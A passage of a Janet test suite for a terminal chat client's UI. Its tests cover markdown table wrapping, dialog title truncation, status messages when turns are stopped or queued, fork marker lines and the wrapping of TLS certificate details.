    (check (string/find "datazz" (rows 2)) (string w "x6: the field, its end in view: " (string/format "%q" rows)))
    (check (string/find "esc  close" (rows 3)) (string w "x6: the keys: " (string/format "%q" rows))))
  (frame/update model (msg/window-size 24 5))
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (find |(string/find "datazz" $) rows) (string "24x5: the stub shows what was typed: " (string/format "%q" rows)))
  (dialog/set-dialog model nil))

(deftest "a 20-column dialog marks a cut title, and a badge goes before its row's name is cut to nothing"
  (def model (m/make-model :session-id "s"))
  (frame/update model (msg/window-size 20 8))
  (dialog/open-picker-dialog model "Shortcuts (74)" @[(dialog/picker-row :label "/help" :value 1)] nil)
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (def title (find |(string/find "Shortcuts" $) rows))
  (check (and title (string/find "…" title) (not (string/find "(7" title))) (string "the cut title says so: " (string/format "%q" rows)))
  (dialog/set-dialog model nil)
  (each w [18 19 20 21 22 23]
    (frame/update model (msg/window-size w 10))
    (dialog/open-picker-dialog model "Sessions" @[(dialog/picker-row :label "Markdown table data" :value 1 :badge ["current" :success])
                                                  (dialog/picker-row :label "other" :value 2)] nil)
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (def row (find |(string/find "M" $) rows))
    (check (and row (string/find "M" row) (not (string/find "› … " row))) (string w ": the name is never a bare …: " (string/format "%q" rows)))
    (dialog/set-dialog model nil)))

(deftest "markdown: a wide table's grid gives each column its longest word, so no word breaks inside a cell and no row starts on a blank"
  (def src (string "| Name | Description | Owner | Status | Created | Updated | Notes |\n|---|---|---|---|---|---|---|\n"
                   "| Authentication service rewrite | Replace the legacy session handling with token-based authentication across every service | Alexandria Montgomery-Smith | In progress | 2024-01-15 09:30 UTC | 2024-03-02 14:10 UTC | Blocked on the security review sessions |\n"
                   "| Billing export | Nightly export of invoices to the warehouse without duplicates | Bartholomew Featherstonehaugh | Done | 2024-02-01 08:00 UTC | 2024-02-20 17:45 UTC | none |"))
  (each w [120 130]
    (def texts (map |($ :text) (filter |(not ($ :rule)) (md/markdown-llines src :width w))))
    (def shown (string/join texts "\n"))
    (check (all |(string/find "│" $) texts) (string w ": a grid\n" shown))
    (each word ["Authentication" "Montgomery-Smith" "Featherstonehaugh" "token-based" "authentication" "duplicates"]
      (check (find |(string/find word $) texts) (string w ": " word " whole on its row:\n" shown)))
    (check (not (find |(or (peg/match ~(* " " (if-not (set " │") 1)) $) (peg/find ~(* "│  " (if-not (set " │") 1)) $)) texts))
           (string w ": no cell row starts on a blank:\n" shown))
    (check (all |(<= (uitext/display-width $) w) texts) (string w ": no line past the width"))))

(deftest "a note said on a short window fits again once the window widens, and goes after its 5 seconds"
  (def model (m/make-model))
  (put model :term-width 30)
  (put model :term-height 10)
  (composer/show-status model "New session: ctrl+s lists the one before")
  (check (= "New session: ctrl+s lists the one before" ((model :composer-status) :text)) "kept whole, not cut to the short window")
  (check (not ((model :composer-status) :held)) "news, not work under way")
  (def [short] (composer/composer-status-lines model 26))
  (check (deep= @["  New session:…"] short) (string/format "cut at a word on the short window's row: %q" short))
  (put model :term-width 100)
  (put model :term-height 24)
  (def [wide] (composer/composer-status-lines model 96))
  (check (deep= @["  New session: ctrl+s lists the one before"] wide) (string/format "whole once wide: %q" wide))
  (put (model :composer-status) :born (- (os/clock :monotonic) 6))
  (check (nil? (composer/active-status model)) "gone after its 5 seconds"))

(deftest "markdown: a record's label column is never narrower than its longest word, so 'Description' is not split"
  (def src (string "| Feature | Description | Status | Owner | Updated | Notes |\n|---|---|---|---|---|---|\n"
                   "| Visual polish | Complete visual and interaction pass over every screen | shipped | design-team | 2026-12-15 | none |"))
  (each w [28 30 32 34 36 38 40 42 43]
    (def texts (map |($ :text) (md/markdown-llines src :width w)))
    (def shown (string/join texts "\n"))
    (check (find |(string/has-prefix? " Description" $) texts) (string w ": the label whole on its row:\n" shown))
    (check (all |(<= (uitext/display-width $) w) texts) (string w ": no line past the width"))))

(deftest "frame: a queued prompt's status and a refused command's say what happened, capitalised, no command names"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 100 30))
  (defn frame-of [payload] @{:type :gateway-frame :frame {"payload" payload}})
  (defn said [] (get-in model [:composer-status :text] ""))
  (frame/update model (frame-of {"type" "gateway_turn_command_result"
                                 "result" {"status" "queued" "command" "start_turn" "command_id" "c-q"}}))
  (check (= "Queued behind the running turn" (said)) (said))
  (each [command words] [["start_turn" "Not sent"] ["steer_turn" "Not added to the turn"] ["cancel_turn" "Could not stop"]]
    (frame/update model (frame-of {"type" "gateway_turn_command_result"
                                   "result" {"status" "rejected" "command" command "command_id" "c-r" "message" "no turn is running"}}))
    (check (= (string words ": no turn is running") (said)) (said))))

(deftest "markdown: a record's value has no blank row where two words each fill the value column"
  (def src (string "| Name | Description | Status |\n|---|---|---|\n"
                   "| one | A long description of the work | started, awaiting research findings |"))
  (each w [14 18 22 26 30 34]
    (def texts (map |($ :text) (filter |(not ($ :rule)) (md/markdown-llines src :width w))))
    (check (not (find empty? texts)) (string w ": no blank row in a record:\n" (string/join texts "\n")))))

(deftest "markdown: a narrow table's records keep a value's ordinary words whole, standing the label above its value"
  (def cells ["Migration of the platform" "A long description of reworking the onboarding experience"
              "Platform Infrastructure" "Depends on the migration finishing first"])
  (def src (string "| Name | Description | Owner | Notes | Updated | Region |\n|---|---|---|---|---|---|\n| "
                   (string/join cells " | ") " | soon | everywhere |"))
  (def words (mapcat |(string/split " " $) cells))
  (each w [22 24 26 28 30 32 34 36 40]
    (def texts (map |($ :text) (filter |(not ($ :rule)) (md/markdown-llines src :width w))))
    (def shown (string/join texts "\n"))
    (each t (mapcat |(string/split " " $) texts)
      (when (and (pos? (length t)) (find |(string/find t $) words) (not (index-of t ["Name" "Description" "Owner" "Notes" "Updated" "Region"])))
        (check (index-of t words) (string w ": " t " is a whole word:\n" shown))))))

(deftest "connection: /privacy wraps the fingerprint with its SHA-256 label, never the label alone at a line end"
  (def facts (connection/tls-peer-facts {:version "TLSv1.3" :subject "/CN=*.anthropic.com" :issuer "/C=US/O=Google Trust Services/CN=WE1"
                                         :not-before "20261220000000Z" :not-after "20270119000000Z"
                                         :fingerprint "9a1cff44a2cc5e740123456789abcdef"}))
  (def text (find |(string/has-prefix? "Certificate" $) (map 1 (connection/connection-rows :not-private (merge @{:host "api.anthropic.com" :https true} facts) nil nil))))
  (each width [80 76 70 50 40]
    (def lines (uitext/wrap text width))
    (check (not (find |(string/has-suffix? "SHA-256" (string/trimr $)) lines)) (string/format "%d: %q" width lines))
    (check (find |(string/find "9a1cff44a2cc5e74" $) lines) (string/format "%d: the fingerprint shown: %q" width lines))))

(deftest "connection: /privacy wraps each value with its label, and no line ends or starts on a bare separator"
  (def facts (connection/tls-peer-facts {:version "TLSv1.3" :subject "/CN=*.anthropic.com" :issuer "/C=US/O=Google Trust Services/CN=WE1"
                                         :not-before "20261220000000Z" :not-after "20270119000000Z"
                                         :fingerprint "9a1cff44a2cc5e740123456789abcdef"}))
  (def rows (map 1 (connection/connection-rows :not-private (merge @{:host "api.anthropic.com" :https true :proxy "http://127.0.0.1:35101"} facts) nil nil)))
  (each text (filter |(or (string/has-prefix? "Through" $) (string/has-prefix? "Certificate" $)) rows)
    (each width (range 30 81)
      (def lines (uitext/wrap text width))
      (def said (string/format "%d: %q" width lines))
      (check (not (find |(or (string/has-suffix? "·" $) (string/has-prefix? "·" (string/triml $))) lines)) said)
      (check (not (find |(some (fn [label] (string/has-suffix? label $)) (if (string/has-prefix? "Certificate" text) [" valid" " to" "SHA-256"] [" TLS"])) lines)) said)
      (check (not (find |(string/has-prefix? "1.3" $) lines)) said)
      # `to it' stays with the wire it names, never a row of its own.
      (when (string/has-prefix? "Through" text)
        (check (not (find |(or (= "it" (string/trim $)) (string/has-prefix? "to" (string/trim $))) lines)) said)))))

(deftest "a turn stopped before it took a line typed into it gives the line back and says it was not sent"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 100 30))
  (defn ended [kind id] (frame/fold-event model @{"type" kind "payload" @{} "metadata" @{"turn_id" id "occurred_at" "2026-12-11T00:00:00Z"}}))
  (put model :turn-in-flight "t-1")
  (ig/ingest-pending-input-fact (model :state) "also say kiwi" :prompt-id "c-s" :steer true)
  (ended "turn.cancelled" "t-1")
  (check (= "also say kiwi" (editor/value (model :editor))) (editor/value (model :editor)))
  (check (= "What you added as it ran was not sent: it is back in the composer" (get-in model [:composer-status :text]))
         (get-in model [:composer-status :text]))
  (check (not (find |(= :pending-input ($ :kind)) (get-in model [:state :tail-rows]))) "the row under the bar goes")
  # A draft already typed is never overwritten: the line joins it after a blank line.
  (put model :turn-in-flight "t-2")
  (ig/ingest-pending-input-fact (model :state) "and say yo" :prompt-id "c-t" :steer true)
  (ended "turn.failed" "t-2")
  (check (= "also say kiwi\n\nand say yo" (editor/value (model :editor))) (editor/value (model :editor)))
  (check (= "What you added as it ran was not sent: it is back in the composer" (get-in model [:composer-status :text]))
         (get-in model [:composer-status :text])))

(deftest "a stop with queued prompts and a steer puts all of them in the composer and names both in one status"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 60 20))
  (put model :turn-in-flight "t-1")
  (ig/ingest-pending-input-fact (model :state) "first queued" :prompt-id "q-1")
  (ig/ingest-pending-input-fact (model :state) "second queued" :prompt-id "q-2")
  (ig/ingest-pending-input-fact (model :state) "a steer line" :prompt-id "s-1" :steer true)
  (frame/interrupt-turn model)
  (frame/fold-event model @{"type" "turn.cancelled" "payload" @{} "metadata" @{"turn_id" "t-1" "occurred_at" "2026-12-11T00:00:00Z"}})
  # The steer was typed for the stopped turn, before the prompts queued behind it.
  (check (= "a steer line\n\nfirst queued\n\nsecond queued" (editor/value (model :editor))) (editor/value (model :editor)))
  (check (= "2 queued prompts and what you added as it ran are back in the composer: Enter sends"
            (get-in model [:composer-status :text]))
         (get-in model [:composer-status :text])))

(deftest "a stop nothing answers says how to get out, and a prompt sent while the turn stops waits as the next one"
  (def model (m/make-model :session-id "s-1"))
  (def sent @[])
  (def lane @{:session-id "s-1" :store-path (util/path-join home "no-store.jsonl") :awaiting @{}
              :conn {:send (fn [f] (array/push sent (f "command")))}})
  (put model :client lane)
  (frame/update model (msg/window-size 100 30))
  (put model :turn-in-flight "t-1")
  (def patience frame/stop-patience)
  (defer (set frame/stop-patience patience)
    (set frame/stop-patience [0.05 0.05 0.05])
    (spit (string (lane :store-path) ".owner") `{"pid": 4242, "port": 1}`)
    ((frame/interrupt-turn model))
    (def said (model :composer-status))
    (check (= "cancel_turn" (get (first sent) "type")) (string/format "%j" sent))
    (check (= "The running call does not answer the stop: end process 4242 to stop it, and nodecode starts again by itself"
              (get said :text)) (string/format "%j" said))
    # Typed as the turn stops: the next prompt, no part of the stopped turn.
    (history/replace-composer-text model "more words")
    (def [_ send] (frame/submit model))
    (send)
    (check (= "start_turn" (get (last sent) "type")) (string/format "%j" (last sent)))
    (def row (last (filter |(= :pending-input ($ :kind)) (get-in model [:state :tail-rows]))))
    (check (and row (not (row :steer-p))) (string/format "it waits behind the turn: %j" row))
    (frame/fold-event model @{"type" "turn.cancelled" "payload" @{} "metadata" @{"turn_id" "t-1" "occurred_at" "2026-12-11T00:00:00Z"}})
    (check (= "" (editor/value (model :editor))) "it is not given back: it runs next")
    # A gateway that answered is stopping the turn: nothing more is said.
    (put model :turn-in-flight "t-2")
    (def stop (frame/interrupt-turn model))
    (frame/fold-frame model @{"payload" @{"type" "gateway_turn_command_result"
                                          "result" @{"command" "cancel_turn" "status" "accepted" "command_id" "c-9"}}})
    (composer/show-status model nil)
    (stop)
    (check (nil? (model :composer-status)) "answered: no word of it")
    (check (model :stopping) "and still stopping")))

(deftest "a stop gives back the steer ahead of the queued prompt and the draft, in the order they were typed"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 100 30))
  (put model :turn-in-flight "t-1")
  (ig/ingest-pending-input-fact (model :state) "and add the word green" :prompt-id "s-g" :steer true)
  (ig/ingest-pending-input-fact (model :state) "say purple" :prompt-id "q-p")
  (history/replace-composer-text model "a draft")
  (frame/interrupt-turn model)
  (frame/fold-event model @{"type" "turn.cancelled" "payload" @{} "metadata" @{"turn_id" "t-1" "occurred_at" "2026-12-11T00:00:00Z"}})
  (check (= "and add the word green\n\nsay purple\n\na draft" (editor/value (model :editor))) (editor/value (model :editor)))
  (check (= "1 queued prompt and what you added as it ran are back in the composer: Enter sends"
            (get-in model [:composer-status :text]))
         (get-in model [:composer-status :text])))

(deftest "markdown: a URL column wraps its address instead of squeezing a prose column beside it to 12"
  (def fruits [["Apple" "Red" "A crisp and juicy fruit that grows on trees and is often pressed into sweet cider." "https://en.wikipedia.org/wiki/Apple"]
               ["Banana" "Yellow" "A long curved fruit with soft sweet flesh that is easy to peel and carry as a snack." "https://en.wikipedia.org/wiki/Banana"]
               ["Grape" "Purple" "A small juicy berry that grows in clusters on vines and is eaten fresh, dried as raisins, or made into wine." "https://en.wikipedia.org/wiki/Grape"]
               ["Orange" "Orange" "A round citrus fruit with a bright peel and tangy segments, famous for its vitamin C and refreshing juice." "https://en.wikipedia.org/wiki/Orange_(fruit)"]])
  (def src (string "| Name | Colour | Description | URL |\n|---|---|---|---|\n"
                   (string/join (map |(string "| " (string/join $ " | ") " |") fruits) "\n")))
  (each w [86 90 100]
    (def texts (map |($ :text) (filter |(not ($ :rule)) (md/markdown-llines src :width w))))
    (def shown (string/join texts "\n"))
    (check (all |(string/find "│" $) texts) (string w ": a grid\n" shown))
    (check (<= (length texts) 25) (string/format "%d: at most 6 rows a fruit, not 10: %d\n%s" w (length texts) shown))
    (check (find |(string/find "wikipedia" $) texts) (string w ": the address shown\n" shown))
    (check (all |(<= (uitext/display-width $) w) texts) (string w ": no line past the width"))))

(deftest "a call's row too wide for its words to be cut drops its line counts, then its time, never wrapping inside a part"
  (def row (table :kind :tool-call :tool-name "eval" :tool-args "{\"code\":\"(sleep 3)\"}" :tool-status "complete"
                  :text "done\nok" :started-ms 1000 :ended-ms 4000))
  (put lay/scope :now-ms nil)
  (each w (range 18 46)
    (def rows (map string/trim ((lay/llines-rows @[(lay/run-tail-lline row w)] w) 1)))
    (def said (string/format "%d: %q" w rows))
    (check (= 1 (length rows)) said)
    (check (string/has-prefix? "✓ Waited 3s" (first rows)) said)
    (check (or (string/find "↑ 1 ↓ 2 lines" (first rows)) (not (string/find "↑" (first rows)))) said))
  (check (string/find "· 3.0s" (string/trim (first ((lay/llines-rows @[(lay/run-tail-lline row 30)] 30) 1)))) "the time stays where the counts went")
  (check (string/find "↑ 1 ↓ 2 lines · 3.0s" (first ((lay/llines-rows @[(lay/run-tail-lline row 60)] 60) 1))) "whole where it fits"))

(deftest "a short window's draft of several lines takes the band rows left blank, the landing's all of them, and one row where the transcript needs them"
  (defn draft [model]
    (editor/insert (model :editor) "first line of the draft that is long enough to wrap for sure\nsecond line\nthird line\nfourth line\nfifth"))
  (each [w h] [[40 10] [40 12] [50 11]]
    (def model (m/make-model))
    (frame/update model (msg/window-size w h))
    (draft model)
    (frame/render-state model)
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (def said (string/format "%dx%d: %q" w h rows))
    (check (find |(string/find "second line" $) rows) said)
    (check (find |(string/find "third line" $) rows) said)
    (check (find |(string/find "fifth" $) rows) (string "the caret's line shows: " said))
    (check (<= (count |(string/find "line" $) rows) (min (div h 2) 4)) (string "never past half the window: " said)))
  (def model (m/make-model :session-id "s"))
  (frame/update model (msg/window-size 40 10))
  (ig/ingest-submitted-prompt (model :state) (string/join (seq [i :range [0 14]] (string "earlier line " i)) "\n"))
  (draft model)
  (frame/render-state model)
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (find |(peg/match ~(* "  ↑" :d+ " fifth") $) rows) (string/format "the transcript keeps its rows: %q" rows))
  (check (not (find |(string/find "fourth line" $) rows)) (string/format "one draft row: %q" rows)))


(deftest "the landing on a tiny window gives a draft of several lines half the window"
  (each [w h rows-wanted] [[30 7 3] [30 8 4] [20 6 3]]
    (def model (m/make-model))
    (frame/update model (msg/window-size w h))
    (editor/insert (model :editor) "first line of the draft that is long enough to wrap for sure\nsecond line\nthird line\nfourth line\nfifth")
    (frame/update model (msg/key :up))
    (frame/update model (msg/key :up))
    (frame/render-state model)
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (check (= rows-wanted (m/composer-visible-rows model)) (string/format "%dx%d: %d draft rows: %q" w h rows-wanted rows))
    (check (find |(string/find "third line" $) rows) (string/format "%dx%d: the caret's line shows: %q" w h rows))))

(deftest "markdown: a table whose prose cells are CJK, with no spaces, wraps them in a grid at 80 rather than turning to records"
  (def rows [["桜" "春に淡いピンク色の花を咲かせる日本を代表する花のひとつで古くから愛される"]
             ["富士山" "日本で最も高い山で美しい円錐形の姿は多くの芸術作品に描かれてきた名峰です"]
             ["抹茶" "茶葉を石臼で挽いた粉末状の緑茶で茶道や和菓子に広く使われる伝統的な飲み物"]])
  (def src (string "| 名前 | 説明 |\n|---|---|\n" (string/join (map |(string "| " (string/join $ " | ") " |") rows) "\n")))
  (each w [80 60]
    (def ls (md/markdown-llines src :width w))
    (def texts (map |($ :text) (filter |(not ($ :rule)) ls)))
    (def shown (string/join texts "\n"))
    (check (all |(string/find "│" $) texts) (string w ": a grid, not records\n" shown))
    (check (<= (length texts) 10) (string/format "%d: a header and 3 rows of a few lines each: %d\n%s" w (length texts) shown))
    (check (all |(<= (uitext/display-width $) w) texts) (string w ": no line past the width\n" shown))))

(deftest "markdown: a 6-column table of short two-word phrases wraps them in a grid at 72 and 80 rather than turning to records"
  (def rows [["Hot tea" "Light lunch" "Cool breeze" "Quiet night" "Soft dawn" "Warm soup"]
             ["Fresh bread" "Busy street" "Long walk" "Bright stars" "Early bird" "Red sky"]
             ["Morning Routine" "Coffee break" "Team meeting" "Late dinner" "Gentle rain" "Calm sea"]])
  (def src (string "| Morning | Noon | Evening | Night | Dawn | Dusk |\n|---|---|---|---|---|---|\n"
                   (string/join (map |(string "| " (string/join $ " | ") " |") rows) "\n")))
  (each w [72 80]
    (def ls (md/markdown-llines src :width w))
    (def texts (map |($ :text) (filter |(not ($ :rule)) ls)))
    (def shown (string/join texts "\n"))
    (check (all |(string/find "│" $) texts) (string w ": a grid, not records\n" shown))
    (check (string/has-prefix? "Morning" (first texts)) (string w ": the header row shows\n" shown))
    (check (<= (length texts) 7) (string/format "%d: a header and 3 rows of two lines at most: %d\n%s" w (length texts) shown))
    (check (find |(string/find "Light " $) texts) (string w ": a two-word cell wraps at its blank\n" shown))
    (check (all |(<= (uitext/display-width $) w) texts) (string w ": no line past the width\n" shown))))

(deftest "frame: a fork's transcript marks where its parent's turns end and its own begin"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (frame/update model (msg/window-size 100 30))
  (defn payload [p] (frame/update model @{:type :gateway-frame :frame {"payload" p}}) (frame/update model (msg/tick)))
  (defn turn-evs [sid id text]
    (map |@{"session_id" sid "event" $}
         [(ev "turn.started" {"model" "m1" "provider" "mock"} id)
          (ev "turn.input_committed" {"content" [{"type" "text" "text" text}] "disposition" "started" "role" "user"} id)
          (ev "turn.completed" {"rounds" 1} id)]))
  (defn rows [] (map mouse/plain-frame-row (frame/compose-frame model)))
  (defn at [s] (find-index |(string/find s $) (rows)))
  (def mark "◆ Forked from “Flows main” after turn 2")
  # Its parent's turns, then its own: the line between them, once.
  (payload {"type" "session_stream_resumed" "session_id" "s-1" "replay_chunk_index" 0 "replay_chunk_final" true
            "forked_from" {"session_id" "s-P" "title" "Flows main"}
            "accumulated_frames" [;(turn-evs "s-P" "t1" "say hi in one word") ;(turn-evs "s-P" "t2" "say ok in one word")
                                  ;(turn-evs "s-1" "t3" "say fig in one word")]})
  (check (and (at "say ok in one word") (at mark) (at "say fig in one word")
              (< (at "say ok in one word") (at mark) (at "say fig in one word")))
         (string/format "the line between the parent's turns and its own: %q" (rows)))
  (check (= 1 (length (filter |(string/find "◆ Forked" $) (rows)))) "one line")
  # The same split across two chunks; a fork not yet sent has the line last.
  (payload {"type" "session_resync_required"})
  (payload {"type" "session_stream_resumed" "session_id" "s-1" "replay_chunk_index" 0 "replay_chunk_final" false
            "forked_from" {"session_id" "s-P" "title" "Flows main"}
            "accumulated_frames" [;(turn-evs "s-P" "t1" "say hi in one word") ;(turn-evs "s-P" "t2" "say ok in one word")]})
  (payload {"type" "session_stream_resumed" "session_id" "s-1" "replay_chunk_index" 1 "replay_chunk_final" true
            "forked_from" {"session_id" "s-P" "title" "Flows main"}
            "accumulated_frames" (turn-evs "s-1" "t3" "say fig in one word")})
  (check (and (at mark) (< (at "say ok in one word") (at mark) (at "say fig in one word")))
         (string/format "across chunks: %q" (rows)))
  (check (= 1 (length (filter |(string/find "◆ Forked" $) (rows)))) "still one line")
  (payload {"type" "session_resync_required"})
  (payload {"type" "session_stream_resumed" "session_id" "s-1" "replay_chunk_index" 0 "replay_chunk_final" true
            "forked_from" {"session_id" "s-P" "title" "Flows main"}
            "accumulated_frames" (turn-evs "s-P" "t1" "say hi in one word")})
  (check (and (at "Forked from “Flows main” after turn 1") (< (at "say hi in one word") (at "Forked from")))
         (string/format "standing by, after the turns it carries: %q" (rows)))
  # A session that began on its own has no such line.
  (payload {"type" "session_resync_required"})
  (payload {"type" "session_stream_resumed" "session_id" "s-1" "replay_chunk_index" 0 "replay_chunk_final" true
            "accumulated_frames" (turn-evs "s-1" "t1" "say hi in one word")})
  (check (nil? (at "◆ Forked")) "none on a session of its own"))

(deftest "the landing keeps its mark at 12, 14 and 15 rows, as at 13 and 16: the header's empty rows are its room"
  (each [w h] [[80 12] [80 13] [80 14] [80 15] [80 16] [40 14]]
    (def model (m/make-model :session-id "s-1"))
    (put model :target @{"provider" "mock" "model" "m1" "effort" "medium"})
    (frame/update model (msg/window-size w h))
    (frame/update model (msg/tick))
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (def said (string/format "%dx%d:\n%s" w h (string/join rows "\n")))
    (check (model :home-mark-row) (string "the mark's row is set at " said))
    (check (find |(string/find "▄  ▄  ▄▄▄" $) rows) (string "the mark shows at " said))
    (check (find |(string/find "Tip " $) rows) (string "and the tip under it at " said))))

(deftest "frame: an unsent fork's line says to send a prompt; once kept, that /tree marks the fork point"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (frame/update model (msg/window-size 100 30))
  (put model :standby-fork @{"id" "s-1" "parent_id" "s-P" "title" nil "message_count" 0 "unsent" true})
  (defn payload [p] (frame/update model @{:type :gateway-frame :frame {"payload" p}}) (frame/update model (msg/tick)))
  (defn rows [] (map mouse/plain-frame-row (frame/compose-frame model)))
  (defn line [] (find |(string/find "◆ Forked" $) (rows)))
  (payload {"type" "session_stream_resumed" "session_id" "s-1" "replay_chunk_index" 0 "replay_chunk_final" true
            "forked_from" {"session_id" "s-P" "title" "Flows main"}
            "accumulated_frames"
            (map |@{"session_id" "s-P" "event" $}
                 [(ev "turn.started" {"model" "m1" "provider" "mock"} "t1")
                  (ev "turn.input_committed" {"content" [{"type" "text" "text" "say hi"}] "disposition" "started" "role" "user"} "t1")
                  (ev "turn.completed" {"rounds" 1} "t1")])})
  (check (and (line) (string/find "◆ Forked from “Flows main” after turn 1 · send a prompt to keep it" (line))
              (not (string/find "/tree" (line))))
         (string/format "unsent, /tree lists nothing yet: %q" (line)))
  # Its first prompt keeps it (the submit renders the transcript again).
  (m/keep-unsent-fork model)
  (frame/render-state model)
  (check (and (line) (string/find "◆ Forked from “Flows main” after turn 1 · /tree marks the fork point" (line)))
         (string/format "kept: %q" (line))))

(deftest "frame: an unsent fork's line under a long parent title cuts the title, never 'send a prompt to keep it'"
  (def title "Blue words session with a rather long name that will get cut at")
  (each w [44 60 80 100 120]
    (def model (m/make-model :session-id "s-1"))
    (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
    (frame/update model (msg/window-size w 30))
    (put model :standby-fork @{"id" "s-1" "parent_id" "s-P" "title" nil "message_count" 0 "unsent" true})
    (frame/update model @{:type :gateway-frame
                          :frame {"payload" {"type" "session_stream_resumed" "session_id" "s-1" "replay_chunk_index" 0
                                             "replay_chunk_final" true
                                             "forked_from" {"session_id" "s-P" "title" title}
                                             "accumulated_frames"
                                             (map |@{"session_id" "s-P" "event" $}
                                                  [(ev "turn.started" {"model" "m1" "provider" "mock"} "t1")
                                                   (ev "turn.input_committed" {"content" [{"type" "text" "text" "say hi"}]
                                                                               "disposition" "started" "role" "user"} "t1")
                                                   (ev "turn.completed" {"rounds" 1} "t1")])}}})
    (frame/update model (msg/tick))
    (def line (find |(string/find "◆ Forked" $) (map mouse/plain-frame-row (frame/compose-frame model))))
    (check (and line (string/find "send a prompt to keep it" line)) (string/format "%d: the hint stays: %q" w line))
    (when (>= w 80)
      (check (and line (string/find "after turn 1" line) (string/find "…”" line))
             (string/format "%d: the title is cut inside its quotes: %q" w line)))
    (check (and line (<= (uitext/display-width (string/trimr line)) w)) (string/format "%d: one row: %q" w line))))

(deftest "frame: a fork's head moved above its fork point names the turn it was forked after, not the last one it shows"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (frame/update model (msg/window-size 120 30))
  (defn payload [p] (frame/update model @{:type :gateway-frame :frame {"payload" p}}) (frame/update model (msg/tick)))
  (defn turn-evs [sid id text]
    (map |@{"session_id" sid "event" $}
         [(ev "turn.started" {"model" "m1" "provider" "mock"} id)
          (ev "turn.input_committed" {"content" [{"type" "text" "text" text}] "disposition" "started" "role" "user"} id)
          (ev "turn.completed" {"rounds" 1} id)]))
  (defn rows [] (map mouse/plain-frame-row (frame/compose-frame model)))
  (defn line [] (find |(string/find "◆ Forked" $) (rows)))
  (def from {"session_id" "s-P" "title" "Say the word blue" "turn_id" "t2" "turns" 2})
  # At the fork point: turn 2 is the last it carries.
  (payload {"type" "session_stream_resumed" "session_id" "s-1" "replay_chunk_index" 0 "replay_chunk_final" true
            "forked_from" from
            "accumulated_frames" [;(turn-evs "s-P" "t1" "say blue") ;(turn-evs "s-P" "t2" "run sleep")
                                  ;(turn-evs "s-1" "t3" "say yellow")]})
  (check (and (line) (string/find "◆ Forked from “Say the word blue” after turn 2 · /tree marks the fork point" (line)))
         (string/format "at the fork point: %q" (line)))
  # Moved to turn 1: the replay carries turn 1 alone; the line still names
  # turn 2 and says this line goes on from an earlier turn.
  (payload {"type" "session_resync_required"})
  (payload {"type" "session_stream_resumed" "session_id" "s-1" "replay_chunk_index" 0 "replay_chunk_final" true
            "forked_from" from
            "accumulated_frames" (turn-evs "s-P" "t1" "say blue")})
  (check (and (line) (string/find "after turn 2 · continued from an earlier turn · /tree marks the fork point" (line))
              (not (string/find "after turn 1" (line))))
         (string/format "moved above it: %q" (line))))

(deftest "frame: an unsent fork's line on a 30- or 40-column window still says to send a prompt"
  (each w [30 40]
    (def model (m/make-model :session-id "s-1"))
    (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
    (frame/update model (msg/window-size w 20))
    (put model :standby-fork @{"id" "s-1" "parent_id" "s-P" "title" nil "message_count" 0 "unsent" true})
    (frame/update model @{:type :gateway-frame
                          :frame {"payload" {"type" "session_stream_resumed" "session_id" "s-1" "replay_chunk_index" 0
                                             "replay_chunk_final" true
                                             "forked_from" {"session_id" "s-P" "title" "Say the word blue"}
                                             "accumulated_frames"
                                             (map |@{"session_id" "s-P" "event" $}
                                                  [(ev "turn.started" {"model" "m1" "provider" "mock"} "t1")
                                                   (ev "turn.input_committed" {"content" [{"type" "text" "text" "say hi"}]
                                                                               "disposition" "started" "role" "user"} "t1")
                                                   (ev "turn.completed" {"rounds" 1} "t1")])}}})
    (frame/update model (msg/tick))
    (def line (find |(string/find "◆ Forked" $) (map mouse/plain-frame-row (frame/compose-frame model))))
    (check (and line (string/find "◆ Forked · send to keep" line)) (string/format "%d: the hint stays: %q" w line))
    (check (and line (<= (uitext/display-width (string/trimr line)) w)) (string/format "%d: one row: %q" w line))))

(deftest "the landing never shows fewer fact rows on a taller window, footed or not"
  (each w [40 80]
    # The footer arrives at 14 rows and takes 3: the short landing has the
    # blanks around the composer's box, so 14 rows show what 13 do.
    (each hs [(range 12 25)]
      (var last 0)
      (each h hs
        (def model (m/make-model :session-id "s-1"))
        (put model :target @{"provider" "mock" "model" "m1" "effort" "medium"})
        (frame/update model (msg/window-size w h))
        (frame/update model (msg/tick))
        (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
        (def facts (count |(peg/find ~(* "/" (+ "profile" "cells" "generations") " ") $) rows))
        (check (>= facts last) (string/format "%dx%d shows %d fact rows, under %d one row shorter:\n%s"
                                              w h facts last (string/join rows "\n")))
        (set last facts)))))

(deftest "a wrapped grid table's cells take the whole width its rules span"
  (def head "| Name | Zone | Owner | State | Description | Notes | Rank |")
  (def sep "|---|---|---|---|---|---|---|")
  (def body ["| Alpha Node | East Zone | Ann Lee | Active Now | Handles all inbound routing for the region | Well tuned | Top Score |"
             "| Hub | Zone | Lee | Active | routing moved to the new cluster last week | moved | Score |"])
  (each cw [77 97]
    (def ls (md/markdown-table-llines head sep body :content-width cw))
    (check (some |($ :rule) ls) (string cw ": the table wraps, a rule between its rows"))
    (def widest (max ;(map |(uitext/display-width ($ :text)) (filter |(not ($ :rule)) ls))))
    (check (= cw widest) (string/format "%d columns: the widest row is %d" cw widest))))

(deftest "a running call's row too narrow for its parts wraps between them, never inside one"
  (def row (table :kind :tool-call :tool-name "eval" :tool-args "{\"code\":\"(sleep 3)\"}" :tool-status "running"
                  :text "" :started-ms 1000))
